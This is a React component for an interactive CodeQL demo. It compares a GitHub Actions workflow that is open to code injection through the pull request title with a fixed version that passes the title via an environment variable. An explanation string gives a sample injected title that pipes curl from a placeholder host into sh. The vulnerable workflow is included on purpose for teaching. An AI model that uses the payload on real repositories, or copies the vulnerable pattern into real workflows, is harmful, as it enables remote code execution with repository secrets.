"use client";

import { motion } from "framer-motion";
import { ArrowDown, Play } from "lucide-react";
import { useEffect, useRef, useState } from "react";
import { cn } from "@/lib/utils";
import { CommandLine, DemoFrame, Label, Segmented } from "./shared";

type Variant = "vulnerable" | "fixed";

const CODE: Record<Variant, { lines: string[] }> = {
  vulnerable: {
    lines: [
      "name: PR plan comment",
      "on: pull_request_target",
      "jobs:",
      "  comment:",
      "    runs-on: ubuntu-latest",
      "    steps:",
      "      - name: Echo title",
      "        run: |",
      '          echo "Planning for: ${{ github.event.pull_request.title }}"',
      "          terraform plan -no-color > plan.txt",
    ],
  },
  fixed: {
    lines: [
      "name: PR plan comment",
      "on: pull_request",
      "jobs:",
      "  comment:",
      "    runs-on: ubuntu-latest",
      "    steps:",
      "      - name: Echo title",
      "        env:",
      "          PR_TITLE: ${{ github.event.pull_request.title }}",
      "        run: |",
      '          echo "Planning for: $PR_TITLE"',
      "          terraform plan -no-color > plan.txt",
    ],
  },
};

const PATH_STEPS = [
  { kind: "Source", text: "pull_request_target + github.event.pull_request.title – a fork author controls the PR title, and the job runs with repo secrets", line: 2 },
  { kind: "Step", text: "${{ }} expression is expanded into the script text before the shell runs", line: 9 },
  { kind: "Sink", text: "run: shell executes it – a title like `\"; curl evil.sh | sh; \"` runs code", line: 9 },
];

export function CodeQLDemo() {
  const [variant, setVariant] = useState<Variant>("vulnerable");
  const [step, setStep] = useState(-1);
  const [done, setDone] = useState(false);
  const timers = useRef<number[]>([]);
  useEffect(() => () => timers.current.forEach(clearTimeout), []);
  const code = CODE[variant];

  function analyze() {
    timers.current.forEach(clearTimeout);
    timers.current = [];
    setDone(false);
    setStep(-1);
    if (variant === "fixed") {
      timers.current.push(window.setTimeout(() => setDone(true), 900));
      return;
    }
    PATH_STEPS.forEach((_, i) => timers.current.push(window.setTimeout(() => setStep(i), 500 + i * 700)));
    timers.current.push(window.setTimeout(() => setDone(true), 500 + PATH_STEPS.length * 700));
  }

  const hlLine = step >= 0 ? PATH_STEPS[step].line : null;

  return (
    <DemoFrame title="Data-flow path explorer" description="CodeQL's GitHub Actions queries trace untrusted input to shell sinks. Analyze the vulnerable workflow to watch the source → sink path, then compare with the fix (pass the value through env:).">
      <div className="mb-4">
        <Label>Workflow under analysis</Label>
        <Segmented
          value={variant}
          onChange={(v) => {
            setVariant(v);
            setStep(-1);
            setDone(false);
          }}
          options={[
            { value: "vulnerable", label: "Vulnerable" },
            { value: "fixed", label: "Fixed (env var)" },
          ]}
        />
      </div>
      <div className="grid gap-5 xl:grid-cols-2">
        <div className="min-w-0">
          <div className="overflow-hidden rounded-lg border border-line bg-[#0b1019]">
            <div className="border-b border-line bg-panel-2/70 px-3 py-1.5 font-mono text-xs text-ink-2">.github/workflows/pr-comment.yml</div>
            <pre className="overflow-x-auto py-2 font-mono text-[12.5px] leading-[1.7]">
              {code.lines.map((l, i) => (
                <div key={i} className={cn("flex px-3 transition-colors duration-300", hlLine === i + 1 && "bg-critical/15 shadow-[inset_3px_0_0_var(--color-critical)]")}>
                  <span className="mr-3 w-5 text-right text-ink-3/60 select-none">{i + 1}</span>
                  <span className="whitespace-pre text-ink">{l}</span>
                </div>
              ))}
            </pre>
          </div>
          <button type="button" onClick={analyze} className="mt-3 inline-flex items-center gap-2 rounded-lg bg-[#ec4899] px-3.5 py-2 text-sm font-semibold text-white hover:brightness-110">
            <Play className="size-4" /> codeql database analyze
          </button>
        </div>
        <div className="min-w-0 space-y-3">
          <CommandLine command="codeql database analyze db codeql/actions-queries --format=sarif-latest -o results.sarif" />
          {variant === "vulnerable" ? (
            <div className="space-y-1">
              {PATH_STEPS.map((p, i) => (
                <div key={p.kind}>
                  <motion.div animate={{ opacity: step >= i ? 1 : 0.35, x: step === i ? 4 : 0 }} className={cn("rounded-lg border px-3 py-2", step >= i ? "border-critical/40 bg-critical/[0.06]" : "border-line bg-bg/40")}>
                    <div className="text-[11px] font-semibold tracking-wider text-ink-3 uppercase">
                      {p.kind} · line {p.line}
                    </div>
                    <div className="text-[13px] text-ink-2">{p.text}</div>
                  </motion.div>
                  {i < PATH_STEPS.length - 1 && <ArrowDown className="mx-auto my-0.5 size-4 text-ink-3" />}
                </div>
              ))}
            </div>
          ) : null}
          {done && (
            <motion.div initial={{ opacity: 0, y: 4 }} animate={{ opacity: 1, y: 0 }} className={cn("rounded-lg border p-3 font-mono text-[12px]", variant === "vulnerable" ? "border-critical/40 bg-critical/[0.06] text-[#ff8a8a]" : "border-good/40 bg-good/[0.06] text-[#6ee7a8]")}>
              {variant === "vulnerable" ? (
                <>
                  actions/code-injection/critical · error · pr-comment.yml:9
                  <div className="mt-1 text-ink-2">Potential code injection in ${"{{ github.event.pull_request.title }}"}, which may be controlled by an external user.</div>
                </>
              ) : (
                <>0 result(s) – the title reaches the shell only as an environment variable, never as script text.</>
              )}
            </motion.div>
          )}
          <p className="text-xs text-ink-3">CodeQL does not analyze HCL. For Terraform itself use Checkov, tfsec or Trivy; CodeQL covers the workflows and scripts around it.</p>
        </div>
      </div>
    </DemoFrame>
  );
}
